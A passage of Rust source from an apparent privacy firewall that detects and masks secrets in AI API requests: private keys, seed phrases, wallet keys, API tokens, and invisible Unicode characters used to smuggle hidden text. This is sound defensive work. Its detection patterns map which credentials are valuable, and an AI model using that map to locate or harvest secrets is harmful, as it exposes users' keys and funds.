    ("Shielded Wallet Secret", r#"(?i)(?:nullifying[_ -]?key|revocable[_ -]?key|viewing[_ -]?private[_ -]?key|railgun[_ -]?viewing[_ -]?key|note[_ -]?preimage)["']?[ \t]*[:=\s][ \t]*["']?(?:0x)?[0-9a-f]{40,}\b"#, |s| contains_ascii_case_insensitive(s, "nullifying") || contains_ascii_case_insensitive(s, "revocable") || contains_ascii_case_insensitive(s, "viewing") || contains_ascii_case_insensitive(s, "preimage"), RuleFilter::None),
];
static_regex!(pem_begin_regex, r"-----BEGIN [A-Z0-9 ]*PRIVATE KEY(?: BLOCK)?-----");
static_regex!(pem_end_regex, r"-----END [A-Z0-9 ]*PRIVATE KEY(?: BLOCK)?-----");
static_regex!(seed_label_regex, r#"(?i)\b(?:mnemonic|seed[_ -]?(?:phrase|words)|recovery[_ -]?(?:phrase|words))["']?[ \t]*(?:[:=][ \t]*\|?[ \t]*(?:\r?\n[ \t]*)?|\r?\n[ \t]*)["']?"#);
fn is_pem_body_line(line: &str) -> bool {
    let t = line.trim();
    if t.is_empty() { return false; }
    if let Some((hdr, _)) = t.split_once(':') {
        let h = hdr.trim();
        if !h.is_empty() && h.len() <= 24 && h.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
            && matches!(h.to_ascii_lowercase().as_str(), "proc-type" | "dek-info" | "version" | "comment" | "hash" | "charset")
        { return true; }
    }
    t.len() >= 6 && t.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
}
fn find_pem_private_key_spans(text: &str, stop_at_first: bool) -> Vec<(usize, usize)> {
    let (mut spans, mut pos) = (Vec::new(), 0usize);
    while pos < text.len() {
        let Some(begin) = pem_begin_regex().find_at(text, pos) else { break };
        let after = begin.end();
        let next_begin = pem_begin_regex().find_at(text, after).map(|m| m.start()).unwrap_or(text.len());
        let end_pos = if let Some(end_m) = pem_end_regex().find(&text[after..next_begin]) {
            after + end_m.end()
        } else {
            // Truncated PEM without END footer: consume contiguous PEM headers and base64 key body lines.
            let mut cur = after;
            let mut last_key_end = after;
            while cur < next_begin {
                let rel_nl = text[cur..next_begin].find('\n');
                let line_end = rel_nl.map_or(next_begin, |n| cur + n);
                let line = text[cur..line_end].trim_end_matches('\r');
                if line.trim().is_empty() {
                    cur = if rel_nl.is_some() { line_end + 1 } else { next_begin };
                    continue;
                }
                if is_pem_body_line(line) {
                    last_key_end = line_end;
                    cur = if rel_nl.is_some() { line_end + 1 } else { next_begin };
                } else {
                    break;
                }
            }
            last_key_end
        };
        spans.push((begin.start(), end_pos));
        if stop_at_first { break; }
        pos = end_pos;
    }
    spans
}
struct Bip39Index { words: Vec<&'static [u8]>, offsets: [usize; 27] }
fn bip39_index() -> &'static Bip39Index {
    static IDX: OnceLock<Bip39Index> = OnceLock::new();
    IDX.get_or_init(|| {
        let mut words: Vec<&'static [u8]> = include_str!("bip39_english.txt").lines().map(str::trim).filter(|w| !w.is_empty()).map(str::as_bytes).collect();
        words.sort_unstable();
        let mut offsets = [words.len(); 27];
        for (idx, w) in words.iter().enumerate() {
            let b = (w[0] - b'a') as usize;
            if offsets[b] == words.len() { offsets[b] = idx; }
        }
        for b in (0..26).rev() { if offsets[b] == words.len() { offsets[b] = offsets[b + 1]; } }
        Bip39Index { words, offsets }
    })
}
fn is_bip39_word(idx: &Bip39Index, lower: &[u8]) -> bool {
    let b = (lower[0] - b'a') as usize;
    idx.words[idx.offsets[b]..idx.offsets[b + 1]].binary_search(&lower).is_ok()
}
fn parse_list_prefix(s: &str) -> Option<usize> {
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() && (b[i].is_ascii_whitespace() || matches!(b[i], b',' | b';' | b'|')) { i += 1; }
    if i >= b.len() { return None; }
    if matches!(b[i], b'-' | b'*') && b.get(i + 1).is_some_and(u8::is_ascii_whitespace) {
        i += 1;
        while i < b.len() && b[i].is_ascii_whitespace() { i += 1; }
        return Some(i);
    }
    let open = matches!(b[i], b'#' | b'[');
    if open { i += 1; }
    let ds = i;
    while i < b.len() && b[i].is_ascii_digit() { i += 1; }
    let digits = i - ds;
    if !(1..=2).contains(&digits) { return None; }
    if i < b.len() && matches!(b[i], b'.' | b')' | b':' | b']' | b'-') {
        i += 1;
        while i < b.len() && b[i].is_ascii_whitespace() { i += 1; }
        return Some(i);
    }
    if open && i < b.len() && b[i].is_ascii_whitespace() {
        while i < b.len() && b[i].is_ascii_whitespace() { i += 1; }
        return Some(i);
    }
    None
}
fn is_seed_separator(sep: &str) -> bool {
    if sep.is_empty() { return false; }
    let b = sep.as_bytes();
    if b.iter().all(|c| c.is_ascii_whitespace() || matches!(c, b',' | b';' | b'|')) { return true; }
    parse_list_prefix(sep).is_some_and(|n| n == b.len())
}
fn leading_list_prefix_start(bytes: &[u8], word_start: usize) -> Option<usize> {
    if word_start == 0 { return None; }
    let mut i = word_start;
    while i > 0 && bytes[i - 1].is_ascii_whitespace() && !matches!(bytes[i - 1], b'\n' | b'\r') { i -= 1; }
    if i == 0 { return None; }
    if matches!(bytes[i - 1], b'.' | b')' | b':' | b']' | b'-') {
        let mut j = i - 1;
        let de = j;
        while j > 0 && bytes[j - 1].is_ascii_digit() { j -= 1; }
        let digits = de - j;
        if (1..=2).contains(&digits) {
            if j > 0 && matches!(bytes[j - 1], b'#' | b'[') { j -= 1; }
            if j == 0 || bytes[j - 1].is_ascii_whitespace() || matches!(bytes[j - 1], b',' | b';' | b'|' | b'"' | b'\'') {
                return Some(j);
            }
        }
    }
    None
}
fn find_labeled_seed_phrase_spans(text: &str, stop_at_first: bool) -> Vec<(usize, usize)> {
    if !(contains_ascii_case_insensitive(text, "mnemonic")
        || contains_ascii_case_insensitive(text, "phrase")
        || contains_ascii_case_insensitive(text, "seed"))
    { return Vec::new(); }
    let (idx, bytes) = (bip39_index(), text.as_bytes());
    let (mut spans, mut pos) = (Vec::new(), 0usize);
    while pos < text.len() {
        let Some(anchor) = seed_label_regex().find_at(text, pos) else { break };
        let mut i = anchor.end();
        if let Some(p) = parse_list_prefix(&text[i..]) { i += p; }
        let (mut count, mut bip39_hits, mut first_word, mut all_same, mut last_end) = (0usize, 0usize, [0u8; 12], true, i);
        let mut prev_end: Option<usize> = None;
        while i < bytes.len() && count < 24 {
            if let Some(pe) = prev_end {
                let mut next = i;
                while next < bytes.len() && !bytes[next].is_ascii_alphabetic() { next += 1; }
                if next >= bytes.len() || !is_seed_separator(&text[pe..next]) { break; }
                i = next;
            }
            if !bytes[i].is_ascii_alphabetic() { break; }
            let start = i;
            while i < bytes.len() && bytes[i].is_ascii_alphabetic() { i += 1; }
            let (end, len) = (i, i - start);
            if !(3..=12).contains(&len)
                || (end < bytes.len() && (bytes[end].is_ascii_digit() || matches!(bytes[end], b'_' | b'-' | b'/' | b'@' | b':')))
            { break; }
            let mut buf = [0u8; 12];
            for j in 0..len { buf[j] = bytes[start + j].to_ascii_lowercase(); }
            if len <= 8 && is_bip39_word(idx, &buf[..len]) { bip39_hits += 1; }
            if count == 0 { first_word = buf; } else if buf != first_word { all_same = false; }
            count += 1;
            last_end = end;
            prev_end = Some(end);
        }
        if count >= 12 && !all_same && bip39_hits * 4 >= count * 3 {
            let mut span_end = last_end;
            if bytes.get(span_end).is_some_and(|&b| b == b'"' || b == b'\'') && anchor.as_str().ends_with(['"', '\'']) {
                span_end += 1;
            }
            spans.push((anchor.start(), span_end));
            if stop_at_first { break; }
            pos = span_end;
        } else {
            pos = anchor.end();
        }
    }
    spans
}
fn find_bare_bip39_24_spans(text: &str, stop_at_first: bool) -> Vec<(usize, usize)> {
    if text.len() < 95 { return Vec::new(); }
    let (idx, bytes) = (bip39_index(), text.as_bytes());
    let mut spans = Vec::<(usize, usize)>::new();
    let (mut run_len, mut first_start, mut last_end) = (0usize, 0usize, 0usize);
    let (mut first_word, mut has_distinct) = ([0u8; 8], false);
    let flush = |run_len: &mut usize, first_start: usize, last_end: usize, has_distinct: bool, spans: &mut Vec<(usize, usize)>| -> bool {
        let hit = *run_len >= 24 && has_distinct;
        if hit {
            let span_start = leading_list_prefix_start(bytes, first_start).unwrap_or(first_start);
            spans.push((span_start, last_end));
        }
        *run_len = 0;
        hit
    };
    let mut i = 0;
    while i < bytes.len() {
        if !bytes[i].is_ascii_alphabetic() { i += 1; continue; }
        let start = i;
        while i < bytes.len() && bytes[i].is_ascii_alphabetic() { i += 1; }
        let (end, len) = (i, i - start);
        let bad_prev = start > 0
            && (bytes[start - 1].is_ascii_digit()
                || matches!(bytes[start - 1], b'_' | b'-' | b'/' | b'@')
                || (bytes[start - 1] == b'.' && leading_list_prefix_start(bytes, start).is_none()));
        if !(3..=8).contains(&len)
            || bad_prev
            || (end < bytes.len() && (bytes[end].is_ascii_digit() || matches!(bytes[end], b'_' | b'-' | b'/' | b'@' | b':')))
        {
            if run_len > 0 && flush(&mut run_len, first_start, last_end, has_distinct, &mut spans) && stop_at_first {
                return spans;
            }
            continue;
        }
        let mut buf = [0u8; 8];
        for j in 0..len { buf[j] = bytes[start + j].to_ascii_lowercase(); }
        if !is_bip39_word(idx, &buf[..len]) {
            if run_len > 0 && flush(&mut run_len, first_start, last_end, has_distinct, &mut spans) && stop_at_first {
                return spans;
            }
            continue;
        }
        if run_len > 0 && !is_seed_separator(&text[last_end..start])
            && flush(&mut run_len, first_start, last_end, has_distinct, &mut spans) && stop_at_first
        {
            return spans;
        }
        if run_len == 0 {
            first_start = start;
            first_word = buf;
            has_distinct = false;
        } else if buf != first_word {
            has_distinct = true;
        }
        last_end = end;
        run_len += 1;
    }
    if run_len > 0 { flush(&mut run_len, first_start, last_end, has_distinct, &mut spans); }
    spans
}
fn secret_rules() -> &'static [SecretRule] {
    static RULES: OnceLock<Vec<SecretRule>> = OnceLock::new();
    RULES.get_or_init(|| SECRET_RULE_SPECS.iter().map(|&(kind, pat, may_match, filter)| SecretRule { kind, regex: Regex::new(pat).unwrap(), may_match, filter }).collect())
}
static_regex!(env_secret_regex, r#"(?i)\b[A-Z0-9_]{0,80}(?:API_KEY|SECRET_KEY|SECRET_ACCESS_KEY|PRIVATE_KEY|ACCESS_TOKEN|AUTH_TOKEN|API_TOKEN|CLIENT_SECRET|WEBHOOK_SECRET|JWT_SECRET|DATABASE_URL|MONGODB_URI|REDIS_URL|PASSWORD|MNEMONIC|SEED_PHRASE)["']?[ \t]*[:=][ \t]*\|?[ \t]*\n?[ \t]*["']?([^\s"'`,;)]{12,})"#);
static_regex!(placeholder_prefix_regex, r"^(?:\[REDACTED_SECRET\]|\[[A-Z]+_\d+\]|<[^>]+>|\$\{?[A-Za-z0-9_]+\}?|(?i:cloak-[0-9a-f]{64}(?:\b|$)))");
fn has_env_secret_hint(text: &str) -> bool {
    const HINTS: [&str; 14] = ["api_key", "secret_key", "secret_access_key", "private_key", "access_token", "auth_token", "api_token", "client_secret", "webhook_secret", "jwt_secret", "database_url", "mongodb_uri", "redis_url", "seed_phrase"];
    (text.as_bytes().contains(&b'_') && HINTS.iter().any(|h| contains_ascii_case_insensitive(text, h)))
        || ["password", "mnemonic"].iter().any(|h| contains_ascii_case_insensitive(text, h))
}
fn is_placeholder_value(val: &str, exclude_literal_token: bool) -> bool {
    if placeholder_prefix_regex().is_match(val) { return true; }
    let lower = val.to_ascii_lowercase();
    if ["your_", "your-", "changeme", "example", "placeholder", "xxx", "redacted"].iter().any(|p| lower.starts_with(p)) { return true; }
    exclude_literal_token && (lower == "token" || (lower.starts_with("token") && lower.as_bytes().get(5).is_some_and(|&b| !is_ascii_word_byte(b))))
}
fn collect_rule_spans(rule: &SecretRule, text: &str, stop_at_first: bool) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    match rule.filter {
        RuleFilter::None | RuleFilter::ExcludeAnthropicPrefix => {
            for m in rule.regex.find_iter(text) {
                if matches!(rule.filter, RuleFilter::ExcludeAnthropicPrefix) && (m.as_str().starts_with("sk-ant-") || m.as_str().starts_with("sk-prl-infapi-")) { continue; }
                out.push((m.start(), m.end())); if stop_at_first { break; }
            }
        }
        RuleFilter::BearerPlaceholderCheck => {
            for caps in rule.regex.captures_iter(text) {
                if let (Some(full), Some(tok)) = (caps.get(0), caps.get(1)) && !is_placeholder_value(tok.as_str(), true) {
                    out.push((full.start(), full.end())); if stop_at_first { break; }
                }
            }
        }
    }
    out
}
fn find_env_secret_spans<'a>(text: &'a str) -> impl Iterator<Item = (usize, usize)> + 'a {
    env_secret_regex().captures_iter(text).filter_map(|c| { let (f, v) = (c.get(0)?, c.get(1)?); (!is_placeholder_value(v.as_str(), false)).then_some((f.start(), f.end())) })
}
fn replace_spans_with_placeholder(text: &str, spans: &[(usize, usize)], placeholder: &str) -> String {
    let (mut out, mut cursor) = (String::with_capacity(text.len()), 0usize);
    for &(start, end) in spans { if start < cursor || end > text.len() { continue; } out.push_str(&text[cursor..start]); out.push_str(placeholder); cursor = end; }
    out.push_str(&text[cursor..]); out
}
fn is_invisible_smuggling_char(c: char) -> bool {
    matches!(c as u32, 0x00AD | 0x034F | 0x061C | 0x180E | 0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x206F | 0xFE00..=0xFE0F | 0xFEFF | 0xE0000..=0xE007F | 0xE0100..=0xE01EF)
}
fn is_binary_media_base64_data_uri(value: &str) -> bool {
    const P: [&str; 5] = ["data:image/", "data:audio/", "data:video/", "data:application/pdf", "data:application/octet-stream"];
    if !P.iter().any(|p| value.starts_with(p)) { return false; }
    let mut header_end = value.len().min(64);
    while header_end > 0 && !value.is_char_boundary(header_end) { header_end -= 1; }
    let Some(marker) = value[..header_end].find(";base64,") else { return false; };
    let after = &value[marker + 8..];
    !after.is_empty() && after.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'\n' | b'\r'))
}
fn collect_secrets_in_str(s: &str, seen: &mut HashSet<String>, findings: &mut Vec<SecretFinding>) {
    for f in PrivacyShield::detect_secrets(s) { if seen.insert(f.kind.clone()) { findings.push(f); } }
}
fn scan_json_stream_for_secrets(
    body: &[u8],
    seen: &mut HashSet<String>,
    findings: &mut Vec<SecretFinding>,
) -> Result<bool, serde_json::Error> {
    use serde::de::{DeserializeSeed, MapAccess, SeqAccess, Visitor};
    struct Scanner<'a> {
        seen: &'a mut HashSet<String>,
        findings: &'a mut Vec<SecretFinding>,
        is_key: bool,
    }
    impl<'de> DeserializeSeed<'de> for Scanner<'_> {
        type Value = bool;
        fn deserialize<D: serde::Deserializer<'de>>(self, d: D) -> Result<bool, D::Error> {
            d.deserialize_any(self)
        }
    }
    impl<'de> Visitor<'de> for Scanner<'_> {
        type Value = bool;
        fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
            f.write_str("any JSON value")
        }
        fn visit_bool<E>(self, _: bool) -> Result<bool, E> { Ok(false) }
        fn visit_i64<E>(self, _: i64) -> Result<bool, E> { Ok(false) }
        fn visit_u64<E>(self, _: u64) -> Result<bool, E> { Ok(false) }
        fn visit_f64<E>(self, _: f64) -> Result<bool, E> { Ok(false) }
        fn visit_unit<E>(self) -> Result<bool, E> { Ok(false) }
        fn visit_str<E>(self, v: &str) -> Result<bool, E> {
            if self.is_key || !is_binary_media_base64_data_uri(v) {
                collect_secrets_in_str(v, self.seen, self.findings);
            }
            Ok(false)
        }
        fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<bool, A::Error> {
            while seq
                .next_element_seed(Scanner { seen: self.seen, findings: self.findings, is_key: false })?
                .is_some()
            {}
            Ok(false)
        }
        fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<bool, A::Error> {
            while map
                .next_key_seed(Scanner { seen: self.seen, findings: self.findings, is_key: true })?
                .is_some()
            {
                map.next_value_seed(Scanner { seen: self.seen, findings: self.findings, is_key: false })?;
            }
            Ok(true)
        }
    }
    let mut de = serde_json::Deserializer::from_slice(body);
    let is_obj = Scanner { seen, findings, is_key: false }.deserialize(&mut de)?;
    de.end()?;
    Ok(is_obj)
}
fn parse_json_scanning_secrets(
    body: &[u8],
    seen: &mut HashSet<String>,
    findings: &mut Vec<SecretFinding>,
) -> Result<Value, serde_json::Error> {
    use serde::de::{DeserializeSeed, MapAccess, SeqAccess, Visitor};
    struct ValueScanner<'a> {
        seen: &'a mut HashSet<String>,
        findings: &'a mut Vec<SecretFinding>,
    }
    impl<'de> DeserializeSeed<'de> for ValueScanner<'_> {
        type Value = Value;
        fn deserialize<D: serde::Deserializer<'de>>(self, d: D) -> Result<Value, D::Error> {
            d.deserialize_any(self)
        }
    }
    impl<'de> Visitor<'de> for ValueScanner<'_> {
        type Value = Value;
        fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
            f.write_str("any JSON value")
        }
        fn visit_bool<E>(self, v: bool) -> Result<Value, E> { Ok(Value::Bool(v)) }
        fn visit_i64<E>(self, v: i64) -> Result<Value, E> { Ok(Value::Number(v.into())) }
        fn visit_u64<E>(self, v: u64) -> Result<Value, E> { Ok(Value::Number(v.into())) }
        fn visit_f64<E>(self, v: f64) -> Result<Value, E> {
            Ok(serde_json::Number::from_f64(v).map_or(Value::Null, Value::Number))
        }
        fn visit_unit<E>(self) -> Result<Value, E> { Ok(Value::Null) }
        fn visit_str<E>(self, v: &str) -> Result<Value, E> {
            if !is_binary_media_base64_data_uri(v) {
                collect_secrets_in_str(v, self.seen, self.findings);
            }
            Ok(Value::String(v.to_owned()))
        }
        fn visit_string<E>(self, v: String) -> Result<Value, E> {
            if !is_binary_media_base64_data_uri(&v) {
                collect_secrets_in_str(&v, self.seen, self.findings);
            }
            Ok(Value::String(v))
        }
        fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Value, A::Error> {
            let mut vec = Vec::new();
            while let Some(elem) = seq.next_element_seed(ValueScanner {
                seen: self.seen,
                findings: self.findings,
            })? {
                vec.push(elem);
            }
            Ok(Value::Array(vec))
        }
        fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Value, A::Error> {
            let mut obj = serde_json::Map::new();
            while let Some(k) = map.next_key::<String>()? {
                collect_secrets_in_str(&k, self.seen, self.findings);
                let v = map.next_value_seed(ValueScanner {
                    seen: self.seen,
                    findings: self.findings,
                })?;
                obj.insert(k, v);
            }
            Ok(Value::Object(obj))
        }
    }
    let mut de = serde_json::Deserializer::from_slice(body);
    let val = ValueScanner { seen, findings }.deserialize(&mut de)?;
    de.end()?;
    Ok(val)
}
fn scrub_secrets_in_value(value: &mut Value, count: &mut usize) {
    match value {
        Value::String(s) if !is_binary_media_base64_data_uri(s) => { let (cleaned, n) = PrivacyShield::scrub_secrets(s); if n > 0 { *s = cleaned; *count += n; } }
        Value::Array(arr) => arr.iter_mut().for_each(|v| scrub_secrets_in_value(v, count)),
        Value::Object(map) => {
            let mut rebuilt = serde_json::Map::with_capacity(map.len());
            for (k, mut v) in std::mem::take(map) {
                scrub_secrets_in_value(&mut v, count);
                let (clean_k, n) = PrivacyShield::scrub_secrets(&k);
                if n > 0 { *count += n; rebuilt.insert(clean_k, v); } else { rebuilt.insert(k, v); }
            }
            *map = rebuilt;
        }
        _ => {}
    }
}
struct NeuralMaskContext<'a> { detector: Option<&'a dyn NeuralSpanDetector>, failure_policy: NeuralPIIFailurePolicy, degraded_reason: Option<String> }
impl<'a> NeuralMaskContext<'a> {
    fn blocked_err(reason: String) -> PrivacyShieldError { PrivacyShieldError::NeuralPiiUnavailable { message: format!("Blocked before sending: {reason} Download or load Smart masking in Firewall, or choose Send Regex-Only."), reason } }
    fn new(enabled: bool, failure_policy: NeuralPIIFailurePolicy, detector: Option<&'a dyn NeuralSpanDetector>) -> Result<Self, PrivacyShieldError> {
        if !enabled { return Ok(Self { detector: None, failure_policy, degraded_reason: None }); }
        let err = match detector { Some(det) => match det.check_ready() { Ok(()) => return Ok(Self { detector: Some(det), failure_policy, degraded_reason: None }), Err(e) => e }, None => NeuralDetectionError::ModelNotLoaded { status: "model not loaded".into() } };
        let reason = err.user_message();
        match failure_policy { NeuralPIIFailurePolicy::Block => Err(Self::blocked_err(reason)), NeuralPIIFailurePolicy::AllowDegradedRegexOnly => Ok(Self { detector: None, failure_policy, degraded_reason: Some(reason) }) }
    }
    fn mask_in_place(
        &mut self,
        map: &mut RedactionMap,
        text: &mut String,
        compiled_terms: Option<&CompiledPrivateTerms>,
    ) -> Result<usize, PrivacyShieldError> {
        if text.is_empty() {
            return Ok(0);
        }
        let mut current = Cow::Borrowed(text.as_str());
        let mut total = map.apply_pre_neural(&mut current, compiled_terms);
        if let Some(det) = self.detector {
            match det.detect_spans(&current) {
                Ok(spans) if !spans.is_empty() => {
                    let (u, c) = map.replace_neural_spans(&current, &spans);
                    if c > 0 {
                        current = Cow::Owned(u);
                        total += c;
                    }
                }
                Ok(_) => {}
                Err(err) => {
                    let reason = err.user_message();
                    match self.failure_policy {
                        NeuralPIIFailurePolicy::Block => return Err(Self::blocked_err(reason)),
                        NeuralPIIFailurePolicy::AllowDegradedRegexOnly => {
                            self.detector = None;
                            self.degraded_reason = Some(reason);
                        }
                    }
                }
            }
        }
        total += map.apply_known_aliases_cached(&mut current);
        if total > 0 {
            let owned = current.into_owned();
            *text = owned;
        }
        Ok(total)
    }
}
fn mask_str_in_place(text: &mut String, map: &mut RedactionMap, terms: Option<&CompiledPrivateTerms>) -> usize {
    map.mask_in_place_compiled(text, terms)
}
fn restore_in_place(text: &mut String, map: &RedactionMap) -> usize {
    let r = map.restore(text);
    if r != *text { *text = r; 1 } else { 0 }
}
fn mask_text_or_parts(
    val: &mut Value,
    require_text_type: bool,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
    neural: &mut NeuralMaskContext<'_>,
) -> Result<usize, PrivacyShieldError> {
    let mut count = 0usize;
    match val {
        Value::String(text) => count += neural.mask_in_place(map, text, terms)?,
        Value::Array(parts) => for obj in parts.iter_mut().filter_map(Value::as_object_mut) {
            if require_text_type
                && !matches!(
                    obj.get("type").and_then(Value::as_str),
                    Some("text" | "input_text" | "output_text")
                )
            {
                continue;
            }
            if let Some(Value::String(text)) = obj.get_mut("text") { count += neural.mask_in_place(map, text, terms)?; }
        },
        _ => {}
    }
    Ok(count)
}
fn mask_message(
    message: &mut serde_json::Map<String, Value>,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
    neural: &mut NeuralMaskContext<'_>,
) -> Result<usize, PrivacyShieldError> {
    let mut count = 0usize;
    if let Some(content) = message.get_mut("content") { count += mask_text_or_parts(content, true, map, terms, neural)?; }
    if let Some(Value::Array(calls)) = message.get_mut("tool_calls") {
        for args in calls.iter_mut().filter_map(|c| {
            c.get_mut("function")
                .and_then(Value::as_object_mut)
                .and_then(|f| f.get_mut("arguments"))
        }) {
            if let Value::String(s) = args {
                count += mask_str_in_place(s, map, terms);
            }
        }
    }
    if let Some(Value::String(args)) = message
        .get_mut("function_call")
        .and_then(Value::as_object_mut)
        .and_then(|f| f.get_mut("arguments"))
    {
        count += mask_str_in_place(args, map, terms);
    }
    for key in ["reasoning_content", "reasoning", "name", "refusal"] {
        if let Some(Value::String(text)) = message.get_mut(key) { count += neural.mask_in_place(map, text, terms)?; }
    }
    Ok(count)
}
fn mask_tool_definition(
    tool: &mut serde_json::Map<String, Value>,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
) -> usize {
    let mut count = 0usize;
    if let Some(Value::String(d)) = tool.get_mut("description") { count += mask_str_in_place(d, map, terms); }
    if let Some(Value::Object(fn_obj)) = tool.get_mut("function") { count += mask_function_spec(fn_obj, map, terms); }
    if let Some(Value::Object(schema)) = tool.get_mut("input_schema") { count += mask_schema_doc_fields(schema, map, terms); }
    count
}
fn mask_function_spec(
    fn_obj: &mut serde_json::Map<String, Value>,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
) -> usize {
    let mut count = 0usize;
    if let Some(Value::String(d)) = fn_obj.get_mut("description") { count += mask_str_in_place(d, map, terms); }
    if let Some(Value::Object(params)) = fn_obj.get_mut("parameters") { count += mask_schema_doc_fields(params, map, terms); }
    count
}
fn mask_schema_doc_fields(
    schema: &mut serde_json::Map<String, Value>,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
) -> usize {
    let mut count = 0usize;
    for k in ["description", "title", "default"] {
        if let Some(Value::String(t)) = schema.get_mut(k) { count += mask_str_in_place(t, map, terms); }
    }
    if let Some(Value::Array(ex)) = schema.get_mut("examples") {
        for item in ex.iter_mut() { if let Value::String(t) = item { count += mask_str_in_place(t, map, terms); } }
    }
    for k in ["properties", "$defs", "definitions"] {
        if let Some(Value::Object(e)) = schema.get_mut(k) {
            for obj in e.values_mut().filter_map(Value::as_object_mut) { count += mask_schema_doc_fields(obj, map, terms); }
        }
    }
    for k in ["items", "additionalProperties"] {
        if let Some(Value::Object(obj)) = schema.get_mut(k) { count += mask_schema_doc_fields(obj, map, terms); }
    }
    for k in ["anyOf", "oneOf", "allOf"] {
        if let Some(Value::Array(list)) = schema.get_mut(k) {
            for obj in list.iter_mut().filter_map(Value::as_object_mut) { count += mask_schema_doc_fields(obj, map, terms); }
        }
    }
    count
}
fn mask_responses_input(
    val: &mut Value,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
    neural: &mut NeuralMaskContext<'_>,
) -> Result<usize, PrivacyShieldError> {
    let mut count = 0usize;
    match val {
        Value::String(text) => count += neural.mask_in_place(map, text, terms)?,
        Value::Array(items) => for item in items.iter_mut() {
            match item {
                Value::String(text) => count += neural.mask_in_place(map, text, terms)?,
                Value::Object(obj) => match obj.get("type").and_then(Value::as_str).unwrap_or("") {
                    "function_call" => {
                        if let Some(Value::String(a)) = obj.get_mut("arguments") { count += mask_str_in_place(a, map, terms); }
                    }
                    "function_call_output" => {
                        if let Some(o) = obj.get_mut("output") { count += mask_text_or_parts(o, false, map, terms, neural)?; }
                    }
                    _ => {
                        if obj.contains_key("content") || obj.contains_key("role") {
                            count += mask_message(obj, map, terms, neural)?;
                        }
                        if let Some(Value::String(t)) = obj.get_mut("text") { count += neural.mask_in_place(map, t, terms)?; }
                    }
                },
                _ => {}
            }
        },
        _ => {}
    }
    Ok(count)
}
fn mask_value_strings_recursively(
    val: &mut Value,
    map: &mut RedactionMap,
    terms: Option<&CompiledPrivateTerms>,
) -> usize {
    match val {
        Value::String(t) => mask_str_in_place(t, map, terms),
        Value::Array(arr) => arr.iter_mut().fold(0, |a, i| a + mask_value_strings_recursively(i, map, terms)),
        Value::Object(n) => n.values_mut().fold(0, |a, i| a + mask_value_strings_recursively(i, map, terms)),
        _ => 0,
    }
}
// --- Entity Regexes, Scanning & Predicates ---
static_regex!(alias_regex, r"\[(?:ENTITY|EMAIL|ETH|ENS|PATH|IP|PERSON|ORG|PHONE|ADDRESS|ID|FIN|DOB|USER|SHIELDED_ADDR|NOTE_REF)_\d+\]");
static_regex!(shielded_address_regex, r"\b(?:(?i:0zk1[02-9ac-hj-np-z]{50,}|(?:u|zs)1[02-9ac-hj-np-z]{60,})|SEAL_[A-Za-z0-9_-]{64,})\b");
static_regex!(note_ref_regex, r"(?i)\b(?:commitment|nullifier|note[_-]?hash)[ \t]*[:=][ \t]*0[xX][0-9a-fA-F]{64}\b");
static_regex!(unix_home_path_regex, r"/(?:Users|home)/[A-Za-z0-9._-]+(?:/[A-Za-z0-9._@%+-]+)*");
static_regex!(windows_home_path_regex, r"(?i)[A-Za-z]:(?:\\Users\\[A-Za-z0-9._-]+(?:\\[A-Za-z0-9._@%+-]+)*|/Users/[A-Za-z0-9._-]+(?:/[A-Za-z0-9._@%+-]+)*)");
static_regex!(email_regex, r"[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)+");
static_regex!(eth_address_regex, r"0[xX][0-9a-fA-F]{40}");
static_regex!(ens_regex, r"(?i)(?:[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?\.)+eth");
static_regex!(ipv4_regex, r"(?:(?:25[0-5]|2[0-4]\d|1?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|1?\d\d?)");
fn scan_alias_close(bytes: &[u8], open: usize) -> Option<usize> {
    for (scan, &b) in bytes.iter().enumerate().take(bytes.len().min(open + 29)).skip(open + 1) {
        if b == b']' { return (scan - open >= 4).then_some(scan); }
        if !(b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_') { break; }
    }
    None
}
fn is_alias_token(v: &str) -> bool { v.starts_with('[') && v.ends_with(']') && (5..=28).contains(&v.len()) && alias_regex().find(v).is_some_and(|m| m.start() == 0 && m.end() == v.len()) }
fn find_alias_ranges(text: &str) -> Vec<(usize, usize)> { if text.as_bytes().contains(&b'[') { alias_regex().find_iter(text).map(|m| (m.start(), m.end())).collect() } else { Vec::new() } }
fn overlaps_sorted_ranges(start: usize, end: usize, ranges: &[(usize, usize)], index: &mut usize) -> bool {
    while *index < ranges.len() { let (a_s, a_e) = ranges[*index]; if a_e <= start { *index += 1; } else { return a_s < end; } }
    false
}
fn replace_non_alias_matches<'a, F: FnMut(&str, usize, usize, &str) -> Option<Cow<'a, str>>>(
    text: &str,
    regex: &Regex,
    mut on_match: F,
) -> (Option<String>, usize) {
    let Some(first) = regex.find(text) else {
        return (None, 0);
    };
    let alias_ranges = find_alias_ranges(text);
    let (mut out, mut copied, mut a_idx, mut count) = (String::new(), 0, 0, 0);
    let mut next_match = Some(first);
    while let Some(m) = next_match {
        let (st, en, val) = (m.start(), m.end(), m.as_str());
        let adv = || text[st..].chars().next().map(|ch| st + ch.len_utf8());
        let pos = if st == en || overlaps_sorted_ranges(st, en, &alias_ranges, &mut a_idx) {
            let Some(n) = adv() else { break };
            n
